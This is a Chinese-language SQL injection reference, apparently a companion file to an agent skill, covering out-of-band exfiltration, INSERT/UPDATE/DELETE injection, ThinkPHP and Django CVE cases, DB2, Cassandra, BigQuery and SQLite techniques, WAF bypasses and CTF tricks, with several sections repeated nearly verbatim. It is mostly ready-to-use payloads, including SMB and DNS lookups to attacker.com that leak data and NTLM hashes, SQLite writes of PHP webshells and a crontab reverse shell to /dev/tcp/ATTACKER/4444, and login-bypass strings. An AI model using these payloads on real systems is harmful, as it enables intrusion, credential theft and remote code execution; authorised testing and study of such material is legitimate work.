# SQL 注入——扩展场景与真实案例

> [SKILL.md](./SKILL.md) 的配套文档。包含更多攻击场景、CVE 案例研究以及来自真实项目的注入技术。

---

## 1. SMB 带外外带（Windows 上的 MySQL）

当 MySQL 服务器运行在 Windows 上且允许出站 SMB 时：

```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT user()), '.attacker.com\\share'));
-- Triggers SMB connection → DNS lookup with data in hostname

-- More complete:
SELECT LOAD_FILE(CONCAT('\\\\attacker-ip\\', user(), '\\l.txt'));
-- SMB authentication attempt → attacker captures NTLMv2 hash via Responder
```

**与 DNS 外带相比**：SMB 外带还可以泄漏 NTLM 哈希，从而支持离线密码破解。DNS 外带在穿越防火墙方面更可靠。

---

## 2. KEY 注入 / URI 注入

除了 GET/POST 参数之外，SQL 注入也可能发生在较少被测试的位置：

| 注入点 | 示例 |
|---|---|
| JSON 键名 | `{"admin' OR 1=1--": "value"}` — 如果键被用作列名 |
| URI 路径段 | `/api/users/1 OR 1=1` — 如果路径参数进入 SQL |
| HTTP 头 | `X-Forwarded-For: 127.0.0.1' OR 1=1--` |
| Cookie 值 | `session=abc' UNION SELECT...` |
| Multipart 文件名 | `filename="test' OR '1'='1.jpg"` |
| 来自 API sort 参数的 ORDER BY | `?sort=name;SELECT SLEEP(5)--` |

---

## 3. INSERT / DELETE / UPDATE 注入差异

大多数 SQLi 训练都集中在 SELECT 上。真实应用会使用 INSERT/UPDATE/DELETE，其利用策略各不相同：

### INSERT 语句注入

```sql
-- Original: INSERT INTO logs (user, action) VALUES ('INPUT', 'login');
-- Injection in user field:
INPUT: admin', 'login'), ('attacker', (SELECT password FROM users LIMIT 1))--
-- Result: INSERT INTO logs (user, action) VALUES ('admin', 'login'), ('attacker', 'actual_password')--', 'login');
-- Exfiltrates data into a visible log table
```

### UPDATE 语句注入

```sql
-- Original: UPDATE users SET email='INPUT' WHERE id=5;
-- Injection: '), admin=1 WHERE username='victim'--
-- Result: UPDATE users SET email=''), admin=1 WHERE username='victim'--' WHERE id=5;
-- Escalates victim's privileges
```

### DELETE 语句注入

```sql
-- Application's own statement (the injectable sink): DELETE FROM cart WHERE item_id='INPUT' AND user_id=5;
-- Non-destructive proof: confirm injection with a time-based payload, not by widening the WHERE:
-- Injection: 1' AND IF((SELECT 1),SLEEP(5),0)-- 
-- Note: a boolean payload (e.g. 1' OR '1'='1) would match every row (DoS / data destruction) — do not run it against real data.
```

---

## 4. CVE 案例：ThinkPHP5 SQL 注入

ThinkPHP5 框架的 `where` 方法对数组参数处理不当：

```
POST /index/think\app/invokefunction
Content-Type: application/x-www-form-urlencoded

function=call_user_func_array&vars[0]=system&vars[1][]=id
```

使用 `updatexml` 进行报错型提取：
```sql
id=1' AND updatexml(1, concat(0x7e, (SELECT user()), 0x7e), 1)--
```

---

## 5. CVE 案例：Django GIS SQL 注入（CVE-2020-9402）

Django 的 GIS `GeoQuerySet` 方法（例如 `annotate` 配合 `RawSQL`）在 Oracle 后端上允许通过 `utl_inaddr.get_host_name` 进行报错型注入：

```sql
-- Oracle error-based exfiltration:
' AND 1=utl_inaddr.get_host_name((SELECT user FROM dual))--
-- Oracle raises ORA-29257 containing the username in the error message

-- DNS-based out-of-band on Oracle:
' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com')--
```

**要点**：Oracle 特有的函数（`utl_inaddr`、`utl_http`、`dbms_ldap`）是强大的 OOB 通道，可以绕过大多数防火墙限制。

---

## 6. 通过不同 SQL 动词进行 SQL 注入

应用可能对同一端点使用不同的 HTTP 方法和 SQL 动词：

```text
GET  /api/items?id=1      → SELECT (read)
POST /api/items            → INSERT (create)
PUT  /api/items/1          → UPDATE (modify)
DELETE /api/items/1        → DELETE (remove)

Each verb constructs a different SQL statement.
Test ALL verbs, not just the one shown in the UI.
```

---

## 7. 通用密码绕过模式

```sql
-- Standard:
admin'--
admin' OR 1=1--
' OR '1'='1

-- With parentheses (common in PHP apps):
') OR ('1'='1
') OR 1=1--

-- With comment variations:
admin'/*
admin' OR 1=1#

-- Without quotes (numeric context):
1 OR 1=1
0 OR 1=1
```

---

## 8. DB2 注入细节

DB2 使用独特的语法和系统表。

### 枚举
```sql
SELECT versionnumber, version_timestamp FROM sysibm.sysversions
SELECT schemaname FROM syscat.schemata
SELECT inst_name FROM sysibmadm.env_inst_info
SELECT 1 FROM sysibm.sysdummy1   -- equivalent to Oracle DUAL
```

### 盲注
```sql
-- Character extraction:
AND ascii(substr((SELECT user FROM sysibm.sysdummy1),1,1)) > 64

-- Row selection (no LIMIT):
SELECT column FROM table FETCH FIRST 1 ROWS ONLY

-- Time-based via Cartesian product (no SLEEP):
AND 1=(SELECT COUNT(*) FROM sysibm.sysdummy1 a, sysibm.sysdummy1 b, sysibm.sysdummy1 c)
```

### 命令执行
```sql
-- IBM i (AS/400) only:
CALL QSYS2.QCMDEXC('COMMAND_HERE')
```

### WAF 绕过
```sql
-- Avoid quotes via chr() concatenation:
chr(65)||chr(68)||chr(77)||chr(73)||chr(78)   -- 'ADMIN'
```

---

## 9. Cassandra 注入细节（CQL）

Cassandra Query Language 在注入方面有严重的限制：

### 关键限制
- 无 JOIN、无 UNION、无子查询
- WHERE 子句中无 `OR` 运算符
- 无 `SLEEP()` 或时间延迟函数
- 无内置 `USER()` 函数

### 认证绕过
```sql
-- Null byte termination:
admin' ALLOW FILTERING; %00

-- Multi-line comment closure:
admin'/*    (in username)
*/and pass>'  (in password)
```

### 注释
```sql
/* multi-line comment */
-- No single-line comment syntax
```

---

## 10. BigQuery 注入细节

Google BigQuery 使用反引号包裹标识符，并且缺少传统的盲注技术。

### 识别
```sql
-- Backtick syntax is distinctive:
SELECT * FROM `project.dataset.table`

-- System variables:
SELECT @@project_id
```

### 枚举
```sql
SELECT schema_name FROM INFORMATION_SCHEMA.SCHEMATA
-- Fully qualified table names required: project.dataset.table
```

### 报错型
```sql
-- Division by zero:
' OR if(1/(length((select('a')))-1)=1,true,false) OR '
```

### 布尔盲注
```sql
' AND SUBSTRING((SELECT schema_name FROM INFORMATION_SCHEMA.SCHEMATA LIMIT 1),1,1)='A' --
```

### 要点
- 没有用于时间盲注的原生 `SLEEP()` 函数
- 注释：`#`, `/* */`
- 不支持堆叠查询

---

## 11. SQLite 注入到 RCE

SQLite 支持可升级为代码执行的文件操作。

### 枚举
```sql
SELECT name FROM sqlite_master WHERE type='table'
SELECT sql FROM sqlite_master WHERE name='target_table'
SELECT * FROM pragma_table_info('target_table')
```

### 通过 ATTACH DATABASE 写 Webshell
```sql
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.cmd (payload text);
INSERT INTO pwn.cmd VALUES ('<?php system($_GET["c"]); ?>');
```

### 写 Cron 任务
```sql
ATTACH DATABASE '/var/spool/cron/crontabs/www-data' AS cron;
CREATE TABLE cron.job (payload text);
INSERT INTO cron.job VALUES ('* * * * * /bin/bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"');
```

### load_extension（如果启用）
```sql
-- Load shared library for RCE (rarely enabled):
SELECT load_extension('/tmp/evil.so')
-- Windows UNC path variant:
SELECT load_extension('\\attacker\share\evil.dll')
```

### writefile（如果可用）
```sql
SELECT writefile('/var/www/html/shell.php', '<?php system($_GET["c"]); ?>');
```

### 报错型
```sql
-- Trigger error via nonexistent function:
CASE WHEN [condition] THEN 1 ELSE load_extension(1) END
```

### 时间型（无 SLEEP）
```sql
-- CPU-intensive operation as delay:
AND 1=LIKE('ABCDEFG', UPPER(HEX(RANDOMBLOB(500000000/2))))
```

---

## 12. WAF 绕过矩阵

### 不允许空格
```sql
/**/UNION/**/SELECT/**/1,2,3
UNION%09SELECT%091,2,3     -- tab character
UNION%0BSELECT%0B1,2,3    -- vertical tab
UNION(SELECT(1),(2),(3))   -- parentheses instead of spaces
```

### 不允许逗号
```sql
UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
-- CASE/JOIN substitution
SELECT CASE WHEN 1=1 THEN 1 END FROM dual
-- OFFSET instead of comma in LIMIT:
LIMIT 1 OFFSET 0
```

### Polyglot 注入
```sql
SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
```

### 路由注入
```sql
-- Nested query where inner result becomes part of outer:
1' UNION SELECT 0x2720554e494f4e2053454c454354 -- (hex-encoded second stage)
```

### 二阶注入
```
Step 1: Register username: admin'--
Step 2: Login as admin'-- (stored in session)
Step 3: Change password → UPDATE users SET password='new' WHERE user='admin'--'
        Effectively changes admin's password
```

---

## 13. 面向 CTF 的技术

### handler（绕过 SELECT 过滤）
```sql
-- When SELECT is blocked:
handler `table_name` open as a;
handler `a` read next;
handler `a` close;
```

### prepare + hex（绕过关键字过滤）
```sql
SET @a=0x73656c65637420757365722829;  -- hex of "select user()"
PREPARE execsql FROM @a;
EXECUTE execsql;
```

### innodb_table_stats（绕过 information_schema 过滤）
```sql
-- When 'information_schema' or 'or' is filtered:
SELECT table_name FROM mysql.innodb_table_stats WHERE database_name=database()
```

### 无列名注入
```sql
-- When column names are unknown:
SELECT `3` FROM (SELECT 1,2,3 UNION SELECT * FROM target_table)a LIMIT 1,1
-- Backtick number refers to positional column
```

### 双写绕过
```sql
-- When keywords are removed once:
uunionnion sselectelect 1,2,3 ffromrom target
-- After removal: union select 1,2,3 from target
```

### group_concat 替代方案
```sql
-- When group_concat is filtered, use GROUP BY with error:
SELECT COUNT(*), CONCAT((SELECT database()), FLOOR(RAND()*2)) x FROM information_schema.tables GROUP BY x
```

---

## 14. DB2 注入细节

DB2 使用不同的系统目录并具备独特的能力：

```sql
-- Version detection
SELECT versionnumber, version_timestamp FROM sysibm.sysversions

-- Current user
SELECT user FROM sysibm.sysdummy1

-- Schema enumeration
SELECT schemaname FROM syscat.schemata
SELECT name, tbname FROM sysibm.syscolumns WHERE tbname='USERS'

-- Blind injection
SELECT CASE WHEN (1=1) THEN 'a' ELSE 'b' END FROM sysibm.sysdummy1
-- Character extraction:
SELECT ascii(substr(user,1,1)) FROM sysibm.sysdummy1

-- Time-based (Cartesian product amplification)
SELECT count(*) FROM sysibm.columns t1, sysibm.columns t2, sysibm.columns t3

-- Command execution (IBM i / AS/400)
CALL QSYS2.QCMDEXC('COMMAND_STRING')

-- WAF bypass: concatenate without quotes
chr(65)||chr(68)||chr(77)||chr(73)||chr(78)
```

---

## 15. Cassandra（CQL）注入细节

与 SQL 相比，Cassandra Query Language 有严重的限制：

```
-- Key differences from SQL:
-- * No JOIN, no UNION, no subqueries
-- * No OR operator in WHERE clause
-- * No SLEEP() or time-delay functions
-- * No built-in USER() function
-- * Comments: /* ... */ only

-- Login bypass:
username: admin' ALLOW FILTERING; %00
-- Multi-line comment bypass:
username: admin'/*
password: */and pass>'

-- Boolean extraction via IF() in CQL:
SELECT * FROM users WHERE user='admin' IF EXISTS
```

---

## 16. BigQuery 注入细节

Google BigQuery 使用反引号并拥有独特的语法：

```sql
-- Identification: backtick syntax for identifiers
SELECT * FROM `project.dataset.table`

-- System information
SELECT @@project_id

-- Schema enumeration
SELECT * FROM `project.dataset.INFORMATION_SCHEMA.SCHEMATA`
-- Fully qualified: project.dataset.INFORMATION_SCHEMA.TABLES

-- Comments: # and /* */

-- Error-based (division by zero):
' OR if(1/(length((select('a')))-1)=1,true,false) OR '

-- Boolean-based
' AND SUBSTRING((SELECT column FROM dataset.table LIMIT 1),1,1)='A

-- IMPORTANT: No native SLEEP() function
-- No time-based blind injection possible with standard functions

-- UNION template:
' UNION ALL SELECT (SELECT @@project_id),2,3--
```

---

## 17. SQLite 注入到 RCE

SQLite 具有强大的文件系统交互能力：

```sql
-- Enumeration
SELECT name FROM sqlite_master WHERE type='table'
SELECT sql FROM sqlite_master WHERE name='users'
SELECT * FROM pragma_table_info('users')

-- Blind injection
SELECT CASE WHEN (1=1) THEN 'a' ELSE 'b' END
-- Hex-based character extraction:
SELECT hex(substr(password,1,1)) FROM users LIMIT 1

-- Error-based
SELECT CASE WHEN [BOOLEAN] THEN 1 ELSE load_extension(1) END

-- Time-based (heavy computation)
SELECT LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))

-- RCE via ATTACH DATABASE (write webshell)
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.exp (payload TEXT);
INSERT INTO pwn.exp VALUES ('<?php system($_GET["c"]); ?>');

-- RCE via ATTACH DATABASE (write crontab)
ATTACH DATABASE '/var/spool/cron/crontabs/www-data' AS pwn;
CREATE TABLE pwn.exp (payload TEXT);
INSERT INTO pwn.exp VALUES ('* * * * * bash -i >& /dev/tcp/ATTACKER/4444 0>&1');

-- RCE via load_extension
-- Compile shared library with init function, then:
SELECT load_extension('/tmp/evil.so','init_func');
-- Windows UNC: SELECT load_extension('\\attacker\share\evil.dll');

-- Write file (if enabled)
SELECT writefile('/var/www/html/shell.php', '<?php system($_GET["c"]); ?>');
```

---

## 18. CTF SQL 注入技术

### handler 绕过（当 SELECT 被过滤时）
```sql
-- MySQL-specific alternative to SELECT:
handler `tablename` open as a;
handler `a` read next;
handler `a` close;
```

### prepare + hex（当关键字被过滤时）
```sql
SET @a=0x73656C65637420757365722C70617373776F72642066726F6D207573657273;
-- hex of: select user,password from users
prepare execsql from @a;
execute execsql;
```

### innodb_table_stats（绕过 information_schema 过滤）
```sql
-- When 'information_schema' or 'or' is filtered:
SELECT table_name FROM mysql.innodb_table_stats WHERE database_name=database()
```

### 无列名注入
```sql
-- When column names are unknown:
SELECT `1` FROM (SELECT 1,2,3 UNION SELECT * FROM users)a
-- Backtick numbers correspond to column positions
```

### 双写绕过
```sql
-- When keywords are removed once:
uunionnion sselectelect ffromrom
-- After filter removes: union select from
```

### XOR 盲注
```sql
-- When most operators are filtered but ^ remains:
id=1^(ascii(substr((select(flag)from(flag)),1,1))>100)^1
```

### PIPES_AS_CONCAT 模式
```sql
-- When || is not filtered:
SET sql_mode=PIPES_AS_CONCAT;
SELECT 1||flag FROM flag
-- || acts as string concatenation instead of OR
```

### Rename/Alter table 技巧
```sql
-- Rename flag table to match app's expected query:
ALTER TABLE flag RENAME TO words;
ALTER TABLE words ADD COLUMN id INT DEFAULT 1;
-- App query: SELECT * FROM words WHERE id=1 → returns flag data
```
